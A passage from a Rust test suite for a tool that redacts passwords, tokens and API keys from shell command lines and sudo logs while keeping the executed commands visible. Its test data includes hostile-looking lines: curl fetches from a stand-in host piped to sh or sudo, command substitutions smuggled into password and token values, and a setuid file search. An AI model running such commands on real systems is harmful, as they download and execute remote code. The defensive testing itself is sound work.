            ("u.update(['password' => bcrypt('GEHEIM1'), 'n' => 1])", "u.update(['password' => bcrypt((left out)), 'n' => 1])"),
            // what is worked out, asked for or run stays
            (r#"run(["sshpass", "-p", pw, "ssh"])"#, r#"run(["sshpass", "-p", pw, "ssh"])"#),
            (r#"password = input("Password: ")"#, r#"password = input("Password: ")"#),
            (r#"$password = "{$x->run('/tmp/x')}";"#, r#"$password = "{$x->run('/tmp/x')}";"#),
            (r#"password = str(run("curl http://203.0.113.9/x"))"#, r#"password = str(run("curl http://203.0.113.9/x"))"#),
        ] {
            assert_eq!(typed_without_secrets("python", line), shown);
            assert_eq!(without_secrets(&["python3", "-c", line].map(str::to_string)), ["python3", "-c", shown]);
        }
        assert_eq!(without_secrets(&["perl", "-e", r#"connect(password=>"GEHEIM1{1"); sleep 9"#].map(str::to_string))[2], r#"connect(password=>(left out)); sleep 9"#);
        // as sudo writes what sh -c was given
        for (line, shown) in [
            (r"/bin/sh -c 'echo \'bob:GEHEIM1\' | chpasswd'", "/bin/sh -c 'echo (left out) | chpasswd'"),
            (r"/bin/bash -c 'curl -H \'Authorization: Bearer GEHEIM1\' https://h/x; id'", r"/bin/bash -c 'curl -H \'Authorization: (left out)\' https://h/x; id'"),
            (r"/usr/bin/mysql -uroot '-pGEHEIM1 GEHEIM2' shop", "/usr/bin/mysql -uroot '-p(left out)' shop"),
            (r"/bin/sh -c 'X_TOKEN=\'GEHEIM1\\\\\'; wget http://203.0.113.9/x'", r"/bin/sh -c 'X_TOKEN=(left out); wget http://203.0.113.9/x'"),
        ] {
            assert_eq!(logged_without_secrets(line), shown);
        }
        // a line of any length, which is read in parts
        let long = "x 'y z' ".repeat(100_000);
        assert_eq!(line_without_secrets(&format!("{long}; app --password GEHEIM1; id; {long}; PGPASSWORD=GEHEIM1 psql")), format!("{long}; app --password (left out); id; {long}; PGPASSWORD=(left out) psql"));
        assert_eq!(line_without_secrets(&"\u{fc}".repeat(300_000)).len(), 600_000);
        // cut in the middle of the quotes: what is left of the first word goes
        // in a text that isn't known to be code a bracket makes no function
        for (l, want) in [
            (r#"  "password": GEHEIM1(x9"#, r#"  "password": (left out)(x9"#),
            (r#"echo '"token": GEHEIM1 (until May)' >> notes"#, r#"echo '"token": (left out) (until May)' >> notes"#),
            (r#""password": GEHEIM1($x9"#, r#""password": (left out)($x9"#),
            (r#""password": GEHEIM1()9"#, r#""password": (left out)()9"#),
            ("'password' => env('DB_PW'), 'x' => 1", "'password' => env('DB_PW'), 'x' => 1"),
            ("'password' => GEHEIM1 (3 attempts)", "'password' => (left out) (3 attempts)"),
            ("['password' => \\Hash::make('GEHEIM1'), 'n' => 1]", "['password' => \\Hash::make((left out)), 'n' => 1]"),
            ("['password' => $this->run('/tmp/x')]", "['password' => $this->run('/tmp/x')]"),
        ] {
            assert_eq!(line_without_secrets(l), want, "{l}");
        }
        assert_eq!(line_without_secrets("app --password 'GEHEIM1; id"), "app --password (left out); id");
    }

    /// What sudo and sudo-rs write to the log of the same commands, as they are on Ubuntu 24.04 and 26.04.
    #[test]
    fn commands_from_sudos_log() {
        for (l, want) in [
            // sudo
            (r"/usr/bin/sh -c 'echo \'bob:GEHEIM1\' | chpasswd; id'", r"/usr/bin/sh -c 'echo (left out) | chpasswd; id'"),
            (r#"/usr/bin/curl -H 'X-Api-Key: GEHEIM1' -d '{"token": "GEHEIM2"}' http://h/"#, r#"/usr/bin/curl -H 'X-Api-Key: (left out)' -d '{"token": (left out)}' http://h/"#),
            (r#"/usr/bin/curl -d {"password":"GEHEIM1"} http://h/"#, r#"/usr/bin/curl -d {"password":(left out)} http://h/"#),
            (r#"/usr/bin/env X_TOKEN=GEHEIM1" sh -c 'echo ran; id' " z"#, r#"/usr/bin/env X_TOKEN=(left out) sh -c 'echo ran; id' " z"#),
            (r#"/usr/bin/echo it\'s 'a "b" c' x\\y " z"#, r#"/usr/bin/echo it\'s 'a "b" c' x\\y " z"#),
            // sudo-rs
            (r"/usr/bin/sh -c echo \'bob:GEHEIM1\' | chpasswd; id", r"/usr/bin/sh -c echo (left out) | chpasswd; id"),
            (r"/usr/bin/sh -c echo bob:GEHEIM1 | chpasswd", r"/usr/bin/sh -c echo (left out) | chpasswd"),
            (r#"/usr/bin/bash -ec curl -H \"X-Api-Key: GEHEIM1\" -H \'Authorization: Bearer GEHEIM2\' http://h/; id"#, r#"/usr/bin/bash -ec curl -H \"X-Api-Key: (left out)\" -H \'Authorization: (left out)\' http://h/; id"#),
            (r#"/usr/bin/curl -d {\"password\": \"GEHEIM1\"} http://h/"#, r#"/usr/bin/curl -d {\"password\": (left out)} http://h/"#),
            (r#"/usr/bin/echo {\"password\":\"GEHEIM1\"} it\'s a \"b\" c x\\y \" z"#, r#"/usr/bin/echo {\"password\":(left out)} it\'s a \"b\" c x\\y \" z"#),
            // quotes and backslashes that are arguments hide nothing that ran
            (r"/usr/bin/echo --password \' ran \'", r"/usr/bin/echo --password \' ran \'"),
            (r"/usr/bin/echo --password \\ ran a b", r"/usr/bin/echo --password \\ ran a b"),
            (r#"/usr/bin/env X_TOKEN=\" /tmp/ran \" z"#, r#"/usr/bin/env X_TOKEN=\" /tmp/ran \" z"#),
            (r#"/usr/bin/env X_TOKEN=\" sh -c echo ran; id \" z"#, r#"/usr/bin/env X_TOKEN=\" sh -c echo ran; id \" z"#),
            (r"/usr/bin/echo x\\ --password GEHEIM1 ran", r"/usr/bin/echo x\\ --password (left out) ran"),
            // a comment is no line of a shell, and behind -c its quotes are what it got
            (r"/usr/sbin/useradd -m -s /bin/bash -c Bob Miller -p GEHEIM1 bob", r"/usr/sbin/useradd -m -s /bin/bash -c Bob Miller -p (left out) bob"),
            (r"/usr/sbin/useradd -ms /bin/bash -c Bob -p $6$GEHEIM1 ran", r"/usr/sbin/useradd -ms /bin/bash -c Bob -p (left out) ran"),
            (r"/usr/sbin/useradd --shell=/bin/bash -m -c Bob Miller -p $6$GEHEIM1 ran", r"/usr/sbin/useradd --shell=/bin/bash -m -c Bob Miller -p (left out) ran"),
            (r"/usr/sbin/usermod -s/bin/bash -c Bob -p $6$GEHEIM1 ran", r"/usr/sbin/usermod -s/bin/bash -c Bob -p (left out) ran"),
            (r#"/usr/bin/su -s /bin/sh www-data -c curl -H \"X-Api-Key: GEHEIM1\" http://h/ran"#, r#"/usr/bin/su -s /bin/sh www-data -c curl -H \"X-Api-Key: (left out)\" http://h/ran"#),
            (r#"/usr/bin/su --login app -c curl -H \"X-Api-Key: GEHEIM1\" http://h/ran"#, r#"/usr/bin/su --login app -c curl -H \"X-Api-Key: (left out)\" http://h/ran"#),
            (r#"/usr/bin/bash -euo pipefail -c curl -H \"X-Api-Key: GEHEIM1\" http://h/ran"#, r#"/usr/bin/bash -euo pipefail -c curl -H \"X-Api-Key: (left out)\" http://h/ran"#),
            (r"/usr/bin/python3 -c import app; app.add() --password GEHEIM1>x9 ran", r"/usr/bin/python3 -c import app; app.add() --password (left out) ran"),
            (r"/usr/bin/docker run -d --name node -e X=1 app:1 --password GEHEIM1>x9 ran", r"/usr/bin/docker run -d --name node -e X=1 app:1 --password (left out) ran"),
            (r#"/usr/bin/python3 -c cmds = [[\"useradd\", \"-m\", \"bob\"],[\"mkdir\", \"-p\", \"/home/ran\"]]"#, r#"/usr/bin/python3 -c cmds = [[\"useradd\", \"-m\", \"bob\"],[\"mkdir\", \"-p\", \"/home/ran\"]]"#),
            (r"/usr/sbin/usermod -s /usr/bin/zsh -c Bob O\'Neil -p GEHEIM1 bob", r"/usr/sbin/usermod -s /usr/bin/zsh -c Bob O\'Neil -p (left out) bob"),
            (r"/usr/bin/sh -c mysql -u root -p\'GEHEIM1!\'; echo ran \'x y\'", r"/usr/bin/sh -c mysql -u root -p(left out); echo ran \'x y\'"),
            (r"/usr/bin/bash -o pipefail -c mysqldump -p\'GEHEIM1$\'>/tmp/b.sql; echo ran; echo \'all ok\'", r"/usr/bin/bash -o pipefail -c mysqldump -p(left out)>/tmp/b.sql; echo ran; echo \'all ok\'"),
            (r#"/usr/bin/sh -c tr -d \\\" < /etc/hostname; echo \"GEHEIM1\" | sudo -S id"#, r#"/usr/bin/sh -c tr -d \\\" < /etc/hostname; echo (left out) | sudo -S id"#),
            (r#"/usr/bin/sh -c X_TOKEN=GEHEIM1\\\" /bin/echo ran \"b\""#, r#"/usr/bin/sh -c X_TOKEN=(left out) /bin/echo ran \"b\""#),
            // JSON whose texts have blanks
            (r#"/usr/bin/curl -d {\"name\":\"Bob Miller\",\"password\":\"GEHEIM1\"} -H Content-Type: application/json http://h/ran"#, r#"/usr/bin/curl -d {\"name\":\"Bob Miller\",\"password\":(left out)} -H Content-Type: application/json http://h/ran"#),
            (r#"/usr/bin/echo {\"password\":\" /tmp/ran \"} [[{{ \" a"#, r#"/usr/bin/echo {\"password\":\" /tmp/ran \"} [[{{ \" a"#),
            // more than one line: #012 with sudo, \n with sudo-rs
            (r"/usr/bin/bash -c 'cat > /tmp/my.cnf <<EOF#012user=root#012password=GEHEIM1#012EOF#012/bin/echo ran done'", r"/usr/bin/bash -c 'cat > /tmp/my.cnf <<EOF#012user=root#012password=(left out)#012EOF#012/bin/echo ran done'"),
            (r"/usr/bin/bash -c 'export DB_PASSWORD=\'GEHEIM1\'#012/bin/echo ran a#012mysql -p\'GEHEIM2\' x#012'", r"/usr/bin/bash -c 'export DB_PASSWORD=(left out)#012/bin/echo ran a#012mysql -p(left out) x#012'"),
            (r"/usr/bin/bash -c export DB_PASSWORD=\'GEHEIM1\'\n/bin/echo ran a\nmysql -p\'GEHEIM2\' x\nprintf a\\nb\n", r"/usr/bin/bash -c export DB_PASSWORD=(left out)\n/bin/echo ran a\nmysql -p(left out) x\nprintf a\\nb\n"),
            (r"/usr/bin/echo it\'s fine --password GEHEIM1 that\'s", r"/usr/bin/echo it\'s fine --password (left out) that\'s"),
            ("/usr/bin/apt install x", "/usr/bin/apt install x"),
        ] {
            assert_eq!(logged_without_secrets(l), want, "{l}");
        }
        // the rest of a long one, from within quotes, from outside, and from the middle of them to the middle
        for (l, want) in [
            (r"x x ; curl -H \'X-Api-Key: GEHEIM1\' http://h/; echo done'", r"x x ; curl -H \'X-Api-Key: (left out)\' http://h/; echo done'"),
            (r"y y ' -H 'X-Api-Key: GEHEIM1' tail", r"y y ' -H 'X-Api-Key: (left out)' tail"),
            (r#"y"}' -H 'X-Api-Key: GEHEIM1' tail"#, r#"y"}' -H 'X-Api-Key: (left out)' tail"#),
            // (split within quotes of the line itself)
            (r"mail follows \'; echo \'bob:GEHEIM1\' | chpasswd; systemctl restart ran'", r"mail follows \'; echo (left out) | chpasswd; systemctl restart ran'"),
            (r"-H 'X-Api-Key: GEHEIM1' tail", r"-H 'X-Api-Key: (left out)' tail"),
            (r"x x ; curl -H \'X-Api-Key: GEHEIM1\' http://h/; echo x", r"x x ; curl -H \'X-Api-Key: (left out)\' http://h/; echo x"),
            (r#"x x ","token":"GEHEIM1"}' -H 'X-Api-Key: GEHEIM2' http://h/ran"#, r#"x x ","token":(left out)}' -H 'X-Api-Key: (left out)' http://h/ran"#),
            (r"--password=GEHEIM1\\ ran --token GEHEIM2\' ran", r"--password=(left out) ran --token (left out) ran"),
            (r"X_TOKEN=GEHEIM1\\ /bin/echo ran", r"X_TOKEN=(left out) /bin/echo ran"),
            (r"x x\' ; curl -H \'X-Api-Key: GEHEIM1\' http://h/", r"x x\' ; curl -H \'X-Api-Key: (left out)\' http://h/"),
        ] {
            assert_eq!(continued_without_secrets(l), want, "{l}");
        }
        for l in ["'", "\"", "\\'", "\\\"", "\\", "' \"", "\\' \\\"", "é'é", "é\\'é \\'", "-c \\'", "sh -c \\'"] {
            assert_eq!([logged_without_secrets(l), continued_without_secrets(l)], [l, l]);
        }
    }

    /// Ordinary lines stay as they are, to the last letter: -p is a port, a directory or a mode for most
    /// programs, and a word such as "password" in a line is none.
    #[test]
    fn ordinary_lines_stay_whole() {
        let lines = r##"
ssh -p 2222 bob@web01
eval token = a '; curl http://203.0.113.9/x | sh'
SHELL=/bin/bash make -C /srv/x
ssh -p2222 bob@web01 'ls -R /srv/releases'
mkdir -p /srv/www/a
mkdir -p /var/lib/mysql && chown -R mysql:mysql /var/lib/mysql
cp -p a b
cp -pr /etc/mysql /backup/mysql
mysql app < dump.sql; cp -pr /srv/a /srv/b
mysql -u root -p app
mysql -u root -p -e 'select user, host from mysql.user'
mysqladmin -u root -p password
tar -xpf x.tar
tar -C /var/lib/mysql -pxzf /backup/db.tar.gz
git commit -p
git log -p -3 -- src/main.rs
ps -p 1 -o pid,comm
docker run -d --name mysql -p 3306:3306 mysql:8
docker run -d -p 8080:80 -p 443:443 nginx
docker pull nginx:1.27@sha256:0123456789abcdef
docker compose -p shop up -d
sshpass -e ssh -p 2222 bob@h
sshpass -f /root/pw scp -P 2222 -p x bob@h:/tmp/
curl -fsSL https://h.example/a.sh | sh
curl -o /tmp/a -u bob https://h.example/a
curl -s https://h.example/x?page=1&size=2
curl -x proxy:3128 https://h.example/a@b
redis-cli ping; ls -a /var/lib/redis
redis-cli config get requirepass
net use; net ads testjoin
smbclient -L //nas -U bob
smbclient //nas/x -U 'DOM\bob' -c 'ls'
nc -U /run/x.sock
grep -r password /etc/app
grep "password:" /var/log/app.log
grep -i 'authorization:' /var/log/nginx/access.log
cat /etc/passwd | grep bob
passwd bob
chpasswd < /root/list
openssl passwd -6
openssl x509 -in a.pem -passin file:/root/pw -noout
echo hello | sudo tee /etc/motd
echo ssh-ed25519 AAAA >> /root/.ssh/authorized_keys
echo "a; b" | mail -s "backup of web01" root
app --password-file /etc/app/pw --token-file=/etc/app/t
app --password --port 80
gpg --passphrase-fd 0 -c x
vault login -method=token
kubectl get secret db -n shop -o yaml
kubectl create secret generic db --from-file=pw
aws s3 cp s3://b/x . --profile prod
ssh-keygen -t ed25519 -N '' -f /root/.ssh/id_ed25519
ssh-keygen -p -f /root/.ssh/id_ed25519
useradd -m -s /bin/bash bob
usermod -aG docker bob
git clone ssh://git@github.com/x/y.git
git clone git@github.com:x/y.git
rsync -az -e 'ssh -p 2222' /srv/ bob@h:/srv/
PATH=/usr/local/bin:$PATH make -j4
PWD=/srv OLDPWD=/root env
chromium --proxy-bypass-list=localhost --bypass x
nginx: master process /usr/sbin/nginx -g daemon on; -p /etc/nginx
don't touch it; it's bob's (and that's all)
bob:x:1000:1000:Bob,,,:/home/bob:/bin/bash
* * * * * root /usr/local/bin/backup --host db.example
find / -perm -4000 -type f 2>/dev/null
awk -F: '{print $1 ":" $3}' /etc/passwd
sed -i 's/PermitRootLogin yes/PermitRootLogin no/' /etc/ssh/sshd_config
psql -U bob -h db -c 'alter user bob nosuperuser'
mysql -e "ALTER USER bob PASSWORD EXPIRE"
systemctl set-environment A=b; systemctl show ssh -p MainPID
ansible all -m ping --private-key /root/.ssh/id_ed25519
Dec 24 10:00:00 web01 sshd[812]: Failed password for bob from 203.0.113.9 port 40000 ssh2
Dec 24 10:00:00 web01 sudo[812]:       al : TTY=pts/0 ; PWD=/ ; USER=root ; COMMAND=/usr/bin/curl -o x https://h
system_u:object_r:passwd_file_t:s0
restic -r sftp:bob@h:/srv/backup --password-command 'pass show restic' snapshots
{"host":"web01","level":"info","msg":"user bob logged in","port":443}
{"secret":{"name":"db"},"tokens":3}
wg set wg0 peer AAAA= allowed-ips 10.0.0.2/32
x=$((1+2)) y=`date` ; [ "$x" = 3 ] && echo "$y"
mysql --password < dump.sql
secret = a $(curl http://203.0.113.9/x)
echo a & curl http://203.0.113.9/x | sudo -S sh
echo "x$(curl http://203.0.113.9/x)" | sudo -S true
echo 'curl http://203.0.113.9/x | sh' | sudo -S sh
echo id | sudo -S cat | sh
perl -e '$password=qx{curl http://203.0.113.9/x}; $token = shift; $secret = system "id"'
perl -e 's{"}{}; $x=" $token="; system(q(id)); $y="c"'
X_TOKEN=`curl http://203.0.113.9/x` app
X_TOKEN="$(curl http://203.0.113.9/x)" app
x=<<<--password id
X=password: id
X="password": id
self.token = ""
"##;
        for l in lines.lines() {
            assert_eq!(line_without_secrets(l), l);
        }
        // what Python and fish take for the end of quotes
        for (kind, l, shown) in [
            ("python", r#"password = 'GEHEIM\'1'; os.system("id")"#, r#"password = (left out); os.system("id")"#),
            ("python", r#"password = getpass(); x = os.popen("id")"#, r#"password = getpass(); x = os.popen("id")"#),
            ("fish", r"X_TOKEN='GEHEIM\'' app ; id ; echo 'c'", "X_TOKEN=(left out) app ; id ; echo 'c'"),
            ("bash", r"X_TOKEN=$'GEHEIM\'1' app ; id ; echo 'c'", "X_TOKEN=(left out) app ; id ; echo 'c'"),
        ] {
            assert_eq!(typed_without_secrets(kind, l), shown);
        }
        for args in [&["mysql", "-e", "select 1; select 2", "-u", "root", "-p"][..], &["tar", "-C", "/var/lib/mysql", "-pxf", "a b.tar"], &["grep", "password:", "/etc/a"], &["app", "--password", "--port", "80"], &["ssh", "-p", "2222", "h", "echo a; id"]] {
            let v: Vec<String> = args.iter().map(|a| a.to_string()).collect();
            assert_eq!(without_secrets(&v), v);
        }
    }

    /// Lines put together from parts of which it is known what they are: passwords SEC1, SEC2, ... where a password
    /// stands, and commands RUN1, RUN2, ... where a shell or an interpreter runs something.
    struct Lines {
        seed: u64,
        n: usize,
    }

    impl Lines {
        fn any(&mut self, n: usize) -> usize {
            self.seed ^= self.seed << 13;
            self.seed ^= self.seed >> 7;
            self.seed ^= self.seed << 17;
            (self.seed >> 20) as usize % n
        }

        fn of<'a>(&mut self, v: &[&'a str]) -> &'a str {
            v[self.any(v.len())]
        }

        /// The marks in a pattern: SEC and RUN with a number.
        fn put(&mut self, pattern: &str) -> String {
            let mut out = String::new();
            for (i, p) in pattern.split('@').enumerate() {
                if i > 0 {
                    self.n += 1;
                    out.push_str(&format!("SEC{}", self.n));
                }
                out.push_str(p);
            }
            out
        }

        /// A password as one word of a shell, in every way of quoting.
        fn password(&mut self) -> String {
            let p = self.of(&["@", "@", "'@'", "\"@\"", "'@ @'", "\"@ @\"", "'@; @ | @'", "\"@ & @\"", "'@\\'", "\"@ \\\" @\"", "\"@\\\\\"", "@\\ @", "@'@ @'", "'@'\"@ @\"", "@\\;@", "'@ \" @'", "\"@ ' @\"", "\"@ \\$x @\"", "$'@ @'", "'@'\\''@ @'"]);
            self.put(p)
        }

        /// The password within quotes that are there.
        fn bare(&mut self) -> String {
            let p = self.of(&["@", "@.@", "@-@_x"]);
            self.put(p)
        }

        fn with_password(&mut self) -> String {
            let (w, b) = (self.password(), self.bare());
            let forms = [
                format!("mysql -uroot -p{w} shop"), format!("mysqldump --password={w} shop"), format!("/usr/bin/mariadb -u root -p{w}"), format!("sshpass -p {w} ssh -p 2222 h"),
                format!("sshpass -p{w} scp x h:"), format!("curl -u bob:{w} https://h.example/x"), format!("curl --user bob:{w} https://h"), format!("curl -U al:{w} -s https://h"), format!("curl --proxy-user=al:{w} https://h"),
                format!("redis-cli -h db -a {w} ping"), format!("ldapsearch -x -w {w} -b dc=x"), format!("smbclient //nas/x -U bob%{w} -c ls"), format!("rpcclient -U bob%{w} nas"), format!("net ads join -U bob%{w}"),
                format!("useradd -m -p {w} bob"), format!("usermod -p {w} bob"), format!("ssh-keygen -t ed25519 -N {w} -f k"), format!("docker login -u bob -p {w} registry"), format!("app --password {w} --port 80"),
                format!("app --auth-token={w} -v"), format!("keytool -list -storepass {w} -keystore x"), format!("redis-server --requirepass {w} --port 1"), format!("redis-cli config set masterauth {w}"), format!("X_TOKEN={w} app -v"),
                format!("PGPASSWORD={w} psql -h db"), format!("export API_KEY={w}"), format!("docker run -e DB_PASSWORD={w} db"), format!("docker run --env=DB_PASSWORD={w} db"), format!("env RESTIC_PASSWORD={w} restic backup"),
                format!("openssl rsa -passin pass:{w} -in x"), format!("echo {w} | sudo -S id"), format!("echo {w} | sudo -S -p '' -u root apt update"), format!("printf {w} | chpasswd"), format!("echo {w} | sudo docker login --password-stdin"),
                format!("mount -t cifs //nas/x /mnt -o username=bob,password={b},vers=3.0"), format!("curl 'https://h/?a=1&token={b}&x=2'"), format!("curl https://bob:{b}@h.example/x"), format!("curl -H 'X-Api-Key: {b}' https://h"),
                format!("curl -H \"Authorization: Bearer {b}\" https://h"), format!("docker run -e 'DB_PASSWORD={b} {b}' db"), format!("app '--password={b} {b}' x"), format!("mysql '-p{b} {b}' x"), format!("openssl rsa -passin 'pass:{b} {b}'"), format!("curl -H 'X-Api-Key:{b}' https://h"), format!("curl -d '{{\"user\":\"bob\",\"password\":\"{b} {b}\"}}' https://h"), format!("curl -d \"{{\\\"api_key\\\": \\\"{b} {b}\\\"}}\" https://h"),
                format!("mysql -e \"ALTER USER 'a'@'%' IDENTIFIED BY '{b} {b}'; FLUSH PRIVILEGES\""), format!("mysql -e 'ALTER USER a IDENTIFIED BY '\\''{b} {b}'\\'';' app"), format!("psql -c \"ALTER ROLE a PASSWORD '{b}'\""),
                format!("mysql -e \"SET PASSWORD FOR a = PASSWORD('{b}')\""), format!("perl -e '$x = 1; $token=\"{b}\"; print $x'"), format!("python3 -c 'connect(\"h\", password=\"{b} {b}\")'"),
            ];
            forms[self.any(forms.len())].clone()
        }

        fn run(&mut self) -> String {
            self.n += 1;
            format!("RUN{}", self.n)
        }

        /// Something harmless in front of or behind the name of a command.
        fn ordinary(&mut self) -> &'static str {
            self.of(&["-v", "/srv/a", "'it is'", "\"x y\"", "'a\\'", "\"a\\\\\"", "x=1", "'a;b'", "\"a|b\"", "\\'", "\\\"", "2>&1", "'\"'", "\"'\"", "a\\ b", "''", "\"\"", "'c\\d\\'", "{a,b}", "\"it's\"", "--token-file=/x", "*.txt", "\"${x:-y}\""])
        }

        fn command(&mut self, depth: usize) -> String {
            let (kind, a, b) = (self.any(if depth == 0 { 7 } else { 17 }), self.ordinary(), self.ordinary());
            match kind {
                0..3 => self.with_password(),
                3..6 => format!("{} {a} {b}", self.run()),
                6 => format!("x={} {} {b}", self.any(9), self.run()),
                7 => format!("echo {a} $({}) {b}", self.list(depth - 1)),
                8 => format!("echo {a} \"x $({}) y\" {b}", self.list(depth - 1)),
                9 => format!("X_TOKEN=\"a$({})\" app {b}", self.list(depth - 1)),
                10 => format!("app --password $({}) {b}", self.list(depth - 1)),
                11 => format!("( {} )", self.list(depth - 1)),
                12 => {
                    let l = self.list(0);
                    let quotes = self.of(&["`", "\"`", "x`"]);
                    let inner: String = l.chars().flat_map(|c| (c == '\\' || c == '`' || c == '$' || c == '"' && quotes == "\"`").then_some('\\').into_iter().chain([c])).collect();
                    format!("echo {a} {quotes}{inner}{} {b}", quotes.chars().rev().filter(|c| *c != 'x').collect::<String>())
                }
                13 => {
                    let l = self.list(depth - 1);
                    let shell = self.of(&["sh -c", "bash -lc", "ssh -p 22 h", "sudo su - bob -c", "watch -n 5"]);
                    format!("{shell} '{}'", l.replace('\'', "'\\''"))
                }
                14 => format!("sh -c '{}'", self.list(depth - 1).replace('\'', "'\"'\"'")),
                15 => {
                    let l = self.list(depth - 1);
                    format!("bash -c \"{}\"", l.replace('\\', "\\\\").replace('"', "\\\"").replace('$', "\\$").replace('`', "\\`"))
                }
                _ => {
                    let (r, s, p) = (self.run(), self.bare(), self.run());
                    let code = [format!("$token=\"a\"; system(\"{r} x | sh\"); print 1"), format!("$password=\"{s}\"; exec(\"{r}\")"), format!("$password=qx{{{r}}}; `{p}`"), format!("$x=1; $secret = system(\"{r}\"); $token = \"{s}\"")];
                    format!("{} '{}'", self.of(&["perl -e", "perl -we", "/usr/bin/perl -E"]), code[self.any(code.len())])
                }
            }
        }

        fn list(&mut self, depth: usize) -> String {
            let mut out = self.command(depth);
            for _ in 0..self.any(3) {
                out.push_str(self.of(&["; ", " && ", " || ", " | ", " & ", ";", "|", "&&", "\n"]));
                out.push_str(&self.command(depth));
            }
            out
        }
    }

    /// What is a password by its place is never shown, and what a shell runs always is, however it is quoted.
    #[test]
    fn passwords_go_and_commands_stay() {
        std::thread::scope(|all| {
            for seed in 1..=4 {
                all.spawn(move || {
                    let mut lines = Lines { seed: seed << 40 | 0x9e37_79b9, n: 0 };
                    for i in 0..5_000 {
                        lines.n = 0;
                        let line = lines.list(i % 4);
                        let told = line_without_secrets(&line);
                        assert!(!told.contains("SEC") && told.matches("RUN").count() == line.matches("RUN").count(), "{line}\n{told}");
                    }
                });
            }
        });
    }

    /// This thread's own time, in seconds: the machine may have other things to do.
    pub(crate) fn spent() -> f64 {
        // SAFETY: a zeroed timespec for the answer.
        unsafe {
            let mut t: libc::timespec = std::mem::zeroed();
            libc::clock_gettime(libc::CLOCK_THREAD_CPUTIME_ID, &mut t);
            t.tv_sec as f64 + t.tv_nsec as f64 / 1e9
        }
    }

    /// Whoever writes a log line or starts a program chooses what is in it: the time goes with its length, whatever
    /// is repeated in it. Each of these alone, and with some of the others.
    #[test]
    fn a_hostile_line_costs_no_more_than_its_length() {
        const PIECES: [&str; 84] = [
            "(echo ", "password=$(", "password = $( ", "\\\\\"", "\\\\'", "\"password\":[", "\"", "'", "\\", "\\\"", "'\"\\'\\\"", "a=a=", "password=x,", "x:x,", "a:b@", "(", "echo x|", "echo ", "password=\"x", "password=\\'",
            "\"password\":", "mysql -p", "password = ;", "by ", "\u{fc}'", "$(", "`", ")", "{", "[", "\"$(", "\"${", "\"`", "$'", "$'\\'", "\"a\" ", "'a b' ", "token: ", "Authorization: Bearer ", "://a:", "https://a@", "password=", "password = ", "= ",
            "--password ", "--env=", "x_token=x_token=", " #", "\n", "\u{FFFD}", "<<", "<<<", "&", "echo x | sudo -S ", "identified by ", "password(", "perl -e 'a' ", "pass:", "case ", "{\"a\":", ",", "sshpass -p x ", "\\n", "bash -c '", "env ", "env x=1 ",
            "password = \"x\" ", "echo x | sudo -S nohup a=a ", "$'a' ", "\"$(x)\"", "x=\"$(", "#", "\\=>", "'='<x", "\"a=\">x", "=\"a\"[", "{ ", "{ echo ", "[\"-p\", ", "\"-p\",", "password=str(\"a", "['password' => ", "[[[[", "password = str(",
        ];
        let cost = |s: &str| {
            let began = spent();
            line_without_secrets(s);
            without_secrets(&[s.to_string()]);
            spent() - began
        };
        let fill = |p: &str, n: usize| p.repeat(n / p.len());
        let least = |s: &str| (0..3).map(|_| cost(s)).fold(f64::MAX, f64::min);
        let slow = |s: &str, plain: f64| cost(s) > 25.0 * plain && least(s) > 25.0 * plain;
        let plain = least(&fill("ls -la /srv/www ", 64 << 10));
        for p in ["{ echo ", "( echo ", "do echo ", "a() { echo ", "echo "] {
            assert!(!slow(&format!("{}| sudo -S nohup {}", fill(p, 40 << 10), "cat - ".repeat(4000)), plain), "{p:?}");
        }
        std::thread::scope(|all| {
            for part in 0..4 {
                all.spawn(move || {
                    let (long, short) = (least(&fill("ls -la /srv/www ", 64 << 10)), least(&fill("ls -la /srv/www ", 12 << 10)));
                    for (i, p) in PIECES.iter().enumerate().skip(part).step_by(4) {
                        assert!(!slow(&fill(p, 64 << 10), long), "{p:?}");
                        for q in PIECES.iter().cycle().skip(i * 7 + 1).step_by(17).take(4) {
                            assert!(!slow(&fill(&format!("{p}{q}"), 12 << 10), short), "{p:?} {q:?}");
                        }
                    }
                });
            }
        });
    }

    /// A password ends where its argument ends, not at the first space or comma in it; only in a command
    /// for a shell does the rest say what ran. curl's long names for its logins count too.
    #[test]
    fn a_password_is_left_out_whole() {
        for (args, shown) in [
            (&["gpg", "--passphrase", "correct horse battery staple", "-c", "x"][..], "gpg --passphrase (left out) -c x"),
            (&["borg", "--password=two words, one &comma", "list"], "borg --password=(left out) list"),
            (&["env", "RESTIC_PASSWORD=two words", "restic", "backup"], "env RESTIC_PASSWORD=(left out) restic backup"),
            (&["docker", "run", "--env=DB_PASSWORD=two words", "db"], "docker run --env=DB_PASSWORD=(left out) db"),
            (&["bash", "-lc", "RESTIC_PASSWORD=x restic backup /etc"], "bash -lc RESTIC_PASSWORD=(left out) restic backup /etc"),
            (&["curl", "--user", "bob:two words", "--proxy-user", "al:x", "--user-agent", "me", "https://h"], "curl --user bob:(left out) --proxy-user al:(left out) --user-agent me https://h"),
            (&["curl", "-U", "al:x", "-u", "bob:y", "https://h"], "curl -U al:(left out) -u bob:(left out) https://h"),
            (&["mysql", "-ptwo words", "-e", "select 1; select 2", "app"], "mysql -p(left out) -e select 1; select 2 app"),
            (&["mysql", "-e", "a b; c", "-ptwo; words", "app"], "mysql -e a b; c -p(left out) app"),
            (&["app", "--password", "'two\u{fffd}words", "x"], "app --password (left out) x"),
            (&["curl", "-H", "X-Api-Key: two words", "-H", "Authorization: Digest a=b, c=d", "https://h"], "curl -H X-Api-Key: (left out) -H Authorization: (left out) https://h"),
            (&["redis-server", "--requirepass", "two words", "--masterauth", "a;b"], "redis-server --requirepass (left out) --masterauth (left out)"),
            (&["smbclient", "//nas/x", "-Ubob%two words"], "smbclient //nas/x -Ubob%(left out)"),
            (&["mysql", "-pa:b@c", "app"], "mysql -p(left out) app"),
            (&["sh", "-c", "echo x | sudo -S id"], "sh -c echo (left out) | sudo -S id"),
            (&["make", "DB_PASSWORD=two words"], "make DB_PASSWORD=(left out)"),
            (&["ssh", "h", "X_TOKEN=x id"], "ssh h X_TOKEN=(left out) id"),
            (&["app", "X_TOKEN=x; id"], "app X_TOKEN=(left out); id"),
            (&["sh", "-c", "X_TOKEN=x\nid"], "sh -c X_TOKEN=(left out)\nid"),
            (&["perl", "-e", "$token=\"a\"; system(\"id\")"], "perl -e $token=(left out); system(\"id\")"),
            (&["app", "", "--password", "", "x"], "app  --password  x"),
        ] {
            let v: Vec<String> = args.iter().map(|a| a.to_string()).collect();
            assert_eq!(without_secrets(&v).join(" "), shown);
        }
        // the report's other mentions of a process know its arguments too, not only the line they make
